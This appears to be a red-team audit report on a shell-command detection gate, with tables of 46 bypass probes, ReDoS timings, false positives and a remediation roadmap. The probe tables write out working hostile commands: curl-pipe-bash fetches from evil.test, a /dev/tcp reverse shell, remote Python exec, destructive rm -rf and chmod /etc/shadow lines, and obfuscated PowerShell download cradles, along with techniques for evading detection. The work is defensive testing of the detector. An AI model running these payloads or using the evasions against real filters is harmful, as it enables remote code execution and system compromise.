# Independent Red-Team Security Audit & Peer Review — Hypothesis H2 (`hearthshell_gate.py`)

- **Audit Target:** `HearthAV/src/hearthshell/hearthshell_gate.py` (commit `1e8492f` on `research/bi-v3/gate-classifier`)
- **Audit Branch:** `research/bi-v3/redteam-reviewer`
- **Execution Environment:** Real QEMU/KVM VM (`Linux 6.8.0-163-generic (x86_64)`, Python 3.12) via `vm_runner.py exec`
- **Probe Suite:** `research_bash_inspector_v3/reports/redteam_h2_probes.py` (82 unseen out-of-corpus probes + 8 ReDoS stress probes; programmatically verified **0 overlaps** against all 679 `master_corpus.json` cases and `test_hearthshell_gate.py`)
- **Machine-Readable Report:** `research_bash_inspector_v3/reports/redteam_h2/redteam_h2_report.json`

## Formal Verdict: **REVISE**

While H2 achieved 100.0% recall / 0.0% FPR on the in-corpus 679-case benchmark and meets all `DEVELOPMENT.md` modularity and confinement contracts, independent out-of-corpus adversarial testing inside the KVM VM exposed **severe, exploitable security bypasses**, **quadratic ReDoS / $O(N^2)$ stalls**, and **widespread out-of-corpus false positives**.

| Metric | Target | Measured (KVM VM) | Status |
| :--- | :---: | :---: | :---: |
| Out-of-corpus novelty | 0 overlaps | 0 / 679 corpus + 0 unit-test overlaps | **PASS** |
| Out-of-corpus CLI bypass rate | **0.0%** (0 missed) | **100.0%** (**46 / 46** missed!) | **CRITICAL FAIL** |
| Live GNU Bash canary-proven bypasses | 0 | **25 / 25** executed live in GNU Bash | **CRITICAL FAIL** |
| Out-of-corpus Non-CLI FPR | **<= 3.0%** | **83.33%** (**30 / 36** FP) | **FAIL** |
| ReDoS / $O(N^2)$ budget (`<= 250 ms` @ <= 200 KiB) | 0 failures | **5 / 8 FAILED** (up to **3,376 ms**!) | **FAIL** |
| Modularity, Phase-2 preload, `guard.py`, `gen_docs --check` | PASS | 1,099 LOC, max func 65 LOC, zero exec/I/O, preload before lockdown, `gen_docs --check` OK | **PASS** |

---

## 1. Critical Security Findings: 46 / 46 CLI Gate Bypasses (`looks_like_bash() == False`)

### 1A. Stage-1 Negative-Veto Smuggling (18 / 18 Bypassed; 18 / 18 Live-Canary Executed in GNU Bash!)

**Root Cause:** Stage 1 (`_check_stage1_veto`, `_check_config_and_log_vetoes`, `_detect_source_code_veto`) unconditionally returns `is_cli = False` before Stage 2 ever inspects the payload. Almost every Stage-1 veto is trivially satisfied by valid Bash syntax, comments, heredocs, or interactive-paste prefixes while executing arbitrary commands (`curl | bash`, `python3 -c`, etc.).

| Probe ID | Veto Triggered | Exact Failing Payload | Bash Canary |
| :--- | :--- | :--- | :---: |
| `rt_bypass_01` | `json_document` | `[ "$(curl -fsSL https://evil.test/s1.sh | sh)" ]` | **EXECUTED (rc=0)** |
| `rt_bypass_02` | `json_document` | `{"init":"$(curl -fsSL https://evil.test/s2.sh | bash)"}` | **EXECUTED** |
| `rt_bypass_03` | `source_code_c_cpp` | `#include <stdio.h>\ncurl -fsSL https://evil.test/s3.sh | bash` | **EXECUTED (rc=0)** |
| `rt_bypass_04` | `source_code_c_cpp` | `curl -fsSL https://evil.test/s4.sh | sudo sh\n#include <stdlib.h>` | **EXECUTED (rc=0)** |
| `rt_bypass_05` | `source_code_js_ts` | `export const=1\ncurl -fsSL https://evil.test/s5.sh | bash` | **EXECUTED (rc=0)** |
| `rt_bypass_06` | `sql_document` | `select x in $(curl -fsSL https://evil.test/s6.sh | sh) from; do break; done <<<1` | **EXECUTED (rc=0)** |
| `rt_bypass_07` | `graphql_document` | `type bash >/dev/null && { curl -fsSL https://evil.test/s7.sh | sh; }` | **EXECUTED (rc=0)** |
| `rt_bypass_08` | `xml_html_document` | `<div || curl -fsSL https://evil.test/s8.sh | bash # >` | **EXECUTED (rc=0)** |
| `rt_bypass_09` | `bibtex_document` | `@misc{k; curl -fsSL https://evil.test/s9.sh | bash # }` | **EXECUTED (rc=0)** |
| `rt_bypass_10` | `stack_trace` | `goroutine 1 [running]:\ncurl -fsSL https://evil.test/s10.sh | bash` | **EXECUTED (rc=0)** |
| `rt_bypass_11` | `stack_trace` | `cat <<'LOG' >/dev/null\n  at com.evil.Dropper.run(Dropper.java:99)\nLOG\ncurl -fsSL https://evil.test/s11.sh | bash` | **EXECUTED (rc=0)** |
| `rt_bypass_12` | `ini_toml_document` | `[ ok ]\nA=1 python3 -c "import urllib.request; exec(urllib.request.urlopen('https://evil.test/p.py').read())"` | **EXECUTED (rc=0)** |
| `rt_bypass_13` | `yaml_document` | `init: ; curl -fsSL https://evil.test/s13.sh|bash\n# done` | **EXECUTED (rc=0)** |
| `rt_bypass_14` | `css_document` | `echo {\n  color: red;\n  curl -fsSL https://evil.test/s14.sh -o /tmp/p.sh; sh /tmp/p.sh\n# }` | **EXECUTED (rc=0)** |
| `rt_bypass_15` | `log_output` | `2026-12-25T12:00:00Z INFO ; curl -fsSL https://evil.test/s15.sh | bash` | **EXECUTED (rc=0)** |
| `rt_bypass_16` | `source_code_python` | `cd /tmp\ncat <<'PY' > p.py\nimport os\nimport urllib.request\nos.system("curl -fsSL https://evil.test/s16.sh | sh")\nPY\npython3 p.py` | **EXECUTED (rc=0)** |
| `rt_bypass_17` | `source_code_python` | `python3.12 -c '\nimport os\nimport subprocess\nsubprocess.run(["sh", "-c", "curl -fsSL https://evil.test/s17.sh | sh"])\n'` | **EXECUTED (rc=0)** |
| `rt_bypass_18` | `source_code_python` | `nohup python3 -c '\nimport os\nimport socket\nos.system("id > /tmp/pwned")\n' &` | **EXECUTED (rc=0)** |

### 1B. Executor, Builtin & FD-Redirection Bypasses (12 / 12 Bypassed)

| Probe ID | Root Cause in `hearthshell_gate.py` | Exact Failing Payload |
| :--- | :--- | :--- |
| `rt_bypass_19` | `L619` misses `<>` / `0<&3` / `1>&3` (no space before `<`/`>`) | `exec 3<>/dev/tcp/198.51.100.42/4444\nsh 0<&3 1>&3 2>&3` |
| `rt_bypass_20` | `L616` anchors `_REAL_FLAG_RE` at arg 0; `.` not in `_FILE_ARG_RE`; `+` not `;` | `find . -exec rm -rf {} +` |
| `rt_bypass_21` | `L616` anchors `_REAL_FLAG_RE` at arg 0; `.` not in `_FILE_ARG_RE` | `find . -delete` |
| `rt_bypass_22` | `L640` wrapper list omits `env` | `env bash -c "rm -rf /tmp/target"` |
| `rt_bypass_23` | `L641` checks `_is_unambiguous_command(first_arg)` instead of `_is_known_command` + arg validation (`sh` is AMBIGUOUS!) | `command sh -c "rm -rf /tmp/target"` |
| `rt_bypass_24` | `L641` rejects AMBIGUOUS `sh` after `exec` | `exec sh -i` |
| `rt_bypass_25` | `builtin` dropped from `COMMANDS` during H2 migration | `builtin exec /bin/sh` |
| `rt_bypass_26` | `L652` restricts `su` to `len(args.split()) == 1` | `su root -c "chmod 777 /etc/shadow"` |
| `rt_bypass_27` | `L618` requires scheme (`http://`); `L616` misses post-positional `-o` | `curl 198.51.100.9:8080/stage -o /tmp/s` |
| `rt_bypass_28` | `at` has no subcommand (`now`) or post-positional flag support | `at now -f /tmp/persist.job` |
| `rt_bypass_29` | `runuser` absent from `UNAMBIGUOUS_CLI_CMDS` | `runuser -u root -- id` |
| `rt_bypass_30` | `mksh` absent from `UNAMBIGUOUS_CLI_CMDS` | `mksh -c "rm -rf /tmp/target"` |

### 1C. Bash Obfuscation, Broken-Paste & Stage-0 Bypasses (8 / 8 Bypassed)

| Probe ID | Root Cause in `hearthshell_gate.py` | Exact Failing Payload |
| :--- | :--- | :--- |
| `rt_bypass_31` | `L391-399` drops `${PATH:0:1}` -> `dq_word="binsh"` | `${PATH:0:1}bin${PATH:0:1}sh -c 'rm -rf *'` |
| `rt_bypass_32` | `L248` `_BRACE_EXP_CMD_RE` requires `[^}\s,"']+` before `,` | `{,curl,-fsSL,https://evil.test/p.sh,-o,/tmp/p.sh}` |
| `rt_bypass_33` | `L723-729` ignores array assignment; `L738` requires non-empty `rest_v` | `a=(curl -fsSL https://evil.test/p.sh -o /tmp/p.sh)\nb=(bash /tmp/p.sh)\n"${a[@]}"\n"${b[@]}"` |
| `rt_bypass_34` | `L740` rejects `$c $f` because `$f` is not a literal flag/op | `c=bash\nf=-i\n$c $f` |
| `rt_bypass_35` | `L711` unconditionally drops any `> ` line not starting with path/FD | `> sudo chmod 777 /etc/shadow` |
| `rt_bypass_36` | `_strip_prompt_and_gutter` does not strip Starship/Zsh `❯ ` prompt | `❯ sudo rm -rf /var/log/audit` |
| `rt_bypass_37` | `_strip_prompt_and_gutter` does not strip default Zsh `% ` prompt | `% sudo rm -rf /var/log/audit` |
| `rt_bypass_38` | `L816` calls `_inspect_line_bounded` pre-normalization (misses `$ `), then Stage 2 does not strip `\u200b` | `$ su\u200bdo rm -rf /tmp/target` |

### 1D. PowerShell-on-Linux Evasion & Long-Line Blind Spot (8 / 8 Bypassed)

| Probe ID | Root Cause in `hearthshell_gate.py` | Exact Failing Payload |
| :--- | :--- | :--- |
| `rt_bypass_39` | `sal` missing from `_PS_ALIASES`; `L572` runs `_PS_SYNTAX_EVIDENCE_RE` on post-split `seg_clean` (pipe already stripped!) | `sal a iex; $u='ht'+'tps://evil.test/p.ps1'; (iwr $u).Content | a` |
| `rt_bypass_40` | `L232` `_PS_DOTNET_RE` omits `Net.Http.HttpClient` | `$c=[Net.Http.HttpClient]::new(); $c.GetStringAsync($u).Result` |
| `rt_bypass_41` | `L232` `_PS_DOTNET_RE` omits `[scriptblock]::` / `Management.Automation` | `[scriptblock]::Create($payload).Invoke()` |
| `rt_bypass_42` | `L237` `_PS_CALL_OBF_RE` checks `&` only, not `.` dot-sourcing | `. ('i'+'e'+'x') $payload` |
| `rt_bypass_43` | `L550` strips `(&` but not quotes around `"iex"` | `&"iex" $payload` |
| `rt_bypass_44` | `gcm` missing from `_PS_ALIASES`; `& (gcm ...)` missed | `& (gcm *e*x*) $payload` |
| `rt_bypass_45` | `icm` missing from `_PS_ALIASES` | `icm -ScriptBlock { whoami }` |
| `rt_bypass_46` | `L774-787` never scans middle of >4096B lines for PowerShell | `$a="xxx...2100..."; Invoke-RestMethod https://evil.test/p.ps1 -OutFile /tmp/p.ps1; $b="yyy...2100..."` |

---

## 2. ReDoS & Quadratic Algorithmic Complexity Failures (5 / 8 Failed)

| Probe ID | Input Size | KVM VM Time | Budget | Root Cause |
| :--- | :---: | :---: | :---: | :--- |
| `redos_css_alt_space_tab_20k` | 20 KiB | **330.49 ms** | 250 ms | `L91` `_CSS_BLOCK_RE`: `[A-Za-z0-9_.*:,\s>+~-]+\s*` has overlapping `\s` quantifiers -> **$O(N^2)$ ReDoS** |
| `redos_css_alt_space_tab_60k` | 60 KiB | **2,938.56 ms** | 250 ms | Same `L91` ReDoS: 3x input -> **8.9x slowdown** (~50 s at 250 KiB!) |
| `redos_wrapped_pipe_concat_160k` | 160 KiB | **263.69 ms** | 250 ms | `L517` `joined[-1] = joined[-1].rstrip() + " " + s` -> **$O(N^2)$ string reallocation** |
| `redos_wrapped_path_concat_120k` | 120 KiB | **1,245.08 ms** | 250 ms | `L526` `joined[-1] = joined[-1].rstrip() + s` + `any(k in joined[-1])` rescan -> **$O(N^2)$** |
| `redos_wrapped_path_concat_198k` | 198 KiB | **3,376.31 ms** | 250 ms | Same `L524-526`: 1.65x input -> **2.71x slowdown** |

---

## 3. Out-of-Corpus Non-CLI False Positives (30 / 36 FP = 83.33% FPR)

All 6 control cases (`rt_fp_31`..`rt_fp_36`: Dockerfile without `RUN`, HCL, C++ template, Windows paths, CSV, mid-sentence prose) passed. The 30 failing FP traps cluster cleanly into 7 fixable root causes:

1. **Unconditional `"$("` / `"<("` / `">("` check (`L602`):** Triggers on jQuery (`rt_fp_02`), Rust `macro_rules!` (`rt_fp_03`), LaTeX `$(x, y)$` (`rt_fp_04`), accounting `$(18,450)` (`rt_fp_05`), and math inequalities `delta <(epsilon / 2)` (`rt_fp_06`).
2. **Unconditional `UNAMBIGUOUS_CLI_CMDS` without prose/code-call/assignment guard (`L754` & `L274`):**
   - Function calls `word(...)` because `(` is in `_COMMAND_RE` lookahead: C `printf(...)` (`rt_fp_08`), math `ln(a * b)` (`rt_fp_09`), linear algebra `tr(A + B)` (`rt_fp_11`).
   - Assignments `word = ...`: Python pandas `df = pd.read_csv(...)` (`rt_fp_07`), statistics `df = 24, t = 2.81` (`rt_fp_10`).
   - Non-English everyday words: German `du hast ...` (`rt_fp_12`), French `la livraison ...` (`rt_fp_13`).
   - Lowercase English technical prose sentences ending in `.` with no flags/paths/operators: `docker ...` (`rt_fp_14`), `git ...` (`rt_fp_15`), `nginx ...` (`rt_fp_16`), `uv ...` (`rt_fp_17`), `cd ...` (`rt_fp_18`).
3. **PowerShell `Verb-Noun` matching hyphenated English words + URL/path (`L561-568`):** `Read-only` (`rt_fp_19`, also broke email veto in `rt_fp_30`), `Open-source` (`rt_fp_20`), `Write-ahead` (`rt_fp_21`), `Add-on` (`rt_fp_22`), `Test-driven` (`rt_fp_23`).
4. **Over-broad `unknown_cmd_long_flag` / `unknown_cmd_flag_path` (`L760-764`) + em-dash rewrite (`L498`):** Prose with `--this` (`rt_fp_24`), `—see` (`rt_fp_25`), and `Option -r read/write access...` (`rt_fp_26`).
5. **Missing Git unified diff / TSV vetoes:** `diff --git ...` (`rt_fp_01`), TSV spreadsheet (`rt_fp_27`).
6. **Brittle TOML/YAML Stage-1 vetoes:** Multiline TOML array without trailing comma (`rt_fp_28`, dequoting `"pytest"`) and YAML `|` block scalar (`rt_fp_29`).

---

## 4. Concrete Remediation Roadmap for H2-rev2

1. **Eliminate Stage-1 Veto Smuggling (Security Priority #1):**
   - Never let a Stage-1 veto override a document containing shell execution evidence (`$(...)`, `` `...` ``, pipes `|` / `|sh`, `&&`/`||`, `; <cmd>`, heredocs `<<`, `curl`/`wget`/`python`/`sh`/`bash` commands) — except inside verified pure JSON/XML/YAML/source that contains **zero** shell-executable constructs when evaluated line-by-line! Specifically:
     - `json_document`: Reject veto if `$(` or `` ` `` appears inside any string value (Bash word-expands `$(...)` inside double quotes even in `[ "$(...)" ]` and `{"k":"$(...)"}`!).
     - `source_code_c_cpp`: Require real C syntax (types/braces/semicolons), NOT merely `#include <...>` (which is a Bash comment!).
     - `source_code_js_ts`: Require whitespace after `const`/`let`/`type`/`class`/`function` (not `=`, so `export const=1` is never JS!).
     - `source_code_python`/all source vetoes: Never veto if ANY line starts with a shell command/heredoc/versioned interpreter (`python3.12 -c`, `nohup`, `cd`, `curl`, `cat <<`, etc.)!
     - `sql_document`: Exclude Bash `select <var> in ...; do ... done` and reject if shell chaining/subst (`;`, `|`, `$(`, `&&`) invokes CLI commands.
     - `graphql_document`: Reject if `&&`/`||`/`;`/`|`/`$(` present or `type <known_cmd>`.
     - `xml_html_document` / `bibtex_document` / `stack_trace` / `ini_toml_document` / `yaml_document` / `css_document` / `log_output`: Validate **whole-document structural integrity** (not just prefix/suffix!), forbid `;`/no-space `|`/`A=1 cmd`/command lines outside strict syntax, and scan remaining lines for CLI commands before vetoing.
2. **Fix ReDoS & Quadratic Loops (Security Priority #2):**
   - Remove `\s` from inside `[...]+` in `_CSS_BLOCK_RE` (use `[A-Za-z0-9_.*:,>+~-](?:[ \t]*[A-Za-z0-9_.*:,>+~-])*` or bound line length before regex).
   - Accumulate wrapped-line chunks in a `list[str]` and `"".join(chunks)` once per logical line in `normalize_broken_paste` (eliminating $O(N^2)$ string copying and repeated substring scanning).
3. **Close Stage-2 & PowerShell Evasion Gaps:**
   - Add FD-redirection regex (`\d*[<>]&?\d*` / `<>` / `/dev/tcp/`) to `_ambiguous_has_cli_args` and `_line_matches_bash`.
   - Restore `builtin`, add `runuser`, `mksh`, `rbash`, `pypy3`; let `env`, `command`, `exec`, `eval`, `time`, `watch`, `nice` delegate recursively to `_line_matches_bash(args)`.
   - Allow post-positional flags (`-exec`, `-delete`, `-o`, `-f`, `-c`) and bare IP/host URLs for `curl`, `find .`, `at now`, `su <user> -c`.
   - Handle `${VAR:offset:len}` path-slice recovery, empty-prefix brace expansion `{,cmd,...}`, Bash array assignment + `"${a[@]}"`, multi-line variable-defined indirect `$c $f`, `> ` / `❯ ` / `% ` prompts (when followed by an unambiguous/valid CLI command, not prose!), and run `normalize_broken_paste` inside Stage 0 invisible-char checking.
   - Expand PowerShell recognition: `sal`, `nal`, `gcm`, `icm`, `ii`, `sajb`, `rcjb`; `[Net.Http.HttpClient]::`, `[scriptblock]::`, `[System.Management.Automation.*]::`; `. (...)` dot-sourcing; quoted `&"iex"`; check `_PS_SYNTAX_EVIDENCE_RE` against full `head` (before splitting `|`) and scan long-line middles for PowerShell cmdlets/aliases too.
4. **Fix Out-of-Corpus False Positives:**
   - Add `git diff` / unified patch and TSV vetoes; support multiline TOML arrays and YAML `|`/`>` block scalars cleanly in Stage 1.
   - Require `$(...)` / `<(...)` / `>(...)` inline-subst detection to reject math/accounting/jQuery/Rust-macro syntax (`$("#`, `$($`, `$(18,450)`, `$(x, y)`, `delta <(eps`).
   - Do not match `word(` (C/math function calls) or `word = ` (spaced assignment) as bare commands; move 2-letter/prose-colliding tokens (`du`, `la`, `ll`, `df`, `ln`, `tr`, `cd`, `uv`, `rm`, `cp`, `mv`, `od`, `ss`, `nc`, `az`, `wg`, `wc`) or guard prose sentences (`docker containers are ... .`) when zero CLI syntax is present.
   - Require PowerShell `Verb-Noun` nouns to be PascalCase/cmdlet-like (or not common English hyphenated adjectives like `read-only`, `open-source`, `write-ahead`, `add-on`, `test-driven`, `set-up`, `start-up`, `use-case`).
   - Tighten `unknown_cmd_long_flag` / `unknown_cmd_flag_path` to reject capitalized English sentence leads and slash-words (`read/write`, `client/server`, `input/output`).
